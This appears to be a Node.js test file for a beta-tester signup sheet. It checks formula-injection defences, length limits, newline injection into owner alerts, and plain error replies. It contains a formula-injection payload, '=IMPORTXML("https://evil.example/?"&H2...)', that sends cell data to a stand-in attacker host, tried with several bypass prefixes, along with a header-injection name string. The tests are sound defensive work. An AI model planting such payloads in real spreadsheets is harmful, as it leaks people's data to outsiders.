// What the signup list stores, and that no signup or opt-out is lost or doubled.
const test = require('node:test');
const assert = require('node:assert');
const { load } = require('./google-stand-ins');

const row = (email, status, notes = '') =>
  ['Robin', 'PHL', 'macOS', status, '2026-11-09', '', '', email, '', 'No', '', notes];
const isFormula = v => v !== null && typeof v === 'object' && 'formula' in v;

test('typed values are never stored as formulas', () => {
  const evil = '=IMPORTXML("https://evil.example/?"&H2,"//a")';
  for (const start of ['', ' ', '\t', "'", '+', '==', '\u200b']) {
    const w = load();
    w.signUp({ name: start + evil, platform: start + evil, phone: start + evil, smsOptIn: evil });
    w.post({ action: 'download', email: 'robin@example.com', platform: start + evil, version: start + evil });
    w.post({ action: 'download', email: evil, platform: 'mac-arm', version: '0.2.0-b10' });
    const cells = [...w.testers.rows, ...w.sheets.Downloads.rows].flat();
    assert.deepEqual(cells.filter(isFormula), []);
  }
});

test('typed values are limited in length and form', () => {
  const w = load();
  assert.equal(w.signUp({ name: 'x'.repeat(50000), platform: 'y'.repeat(50000) }).success, true);
  assert.ok(w.people()[0][0].length <= 80);
  assert.ok(w.people()[0][2].length <= 40);
  for (const base of ['', undefined, 'Philadelphia', '=A1', 'phl', 5, {}]) {
    assert.equal(w.signUp({ email: 'other@example.com', base }).success, false, String(base));
  }
  for (const name of ['', '   ', undefined, {}, 5]) {
    assert.equal(w.signUp({ email: 'other@example.com', name }).success, false, JSON.stringify(name));
  }
  assert.equal(w.people().length, 1);
  assert.equal(w.signUp({ email: 'third@example.com', name: '🙂' }).success, true);
  assert.equal(w.people()[1][0], '(no name)');
  w.post({ action: 'download', email: 'x'.repeat(9000), platform: 'p'.repeat(9000), version: 'v'.repeat(9000) });
  assert.ok(w.sheets.Downloads.rows[1].every(c => String(c).length <= 40));
});

test('the alert to the owner cannot be given extra lines', () => {
  const w = load();
  w.signUp({ name: 'Robin\nWelcome email: sent\nhttps://evil.example', platform: 'mac\nOS' });
  assert.ok(!w.alerts[0].subject.includes('\n'));
  assert.equal(w.alerts[0].body.split('\n').length, 8);
});

test('an odd value already in the list does not stop later signups', () => {
  const w = load({ testers: [row(123, 'Subscribed'), row(true, 'Subscribed'), row('', '')] });
  assert.equal(w.signUp().success, true);
  assert.equal(w.sent.length, 1);
});

test('a broken request gets a plain failure, not internals', () => {
  const w = load();
  for (const body of ['', 'null', '[]', '{', '"x"']) {
    const reply = w.post(body);
    assert.equal(reply.success, false);
    assert.ok(['Unknown action', 'failed'].includes(reply.error), reply.error);
  }
});
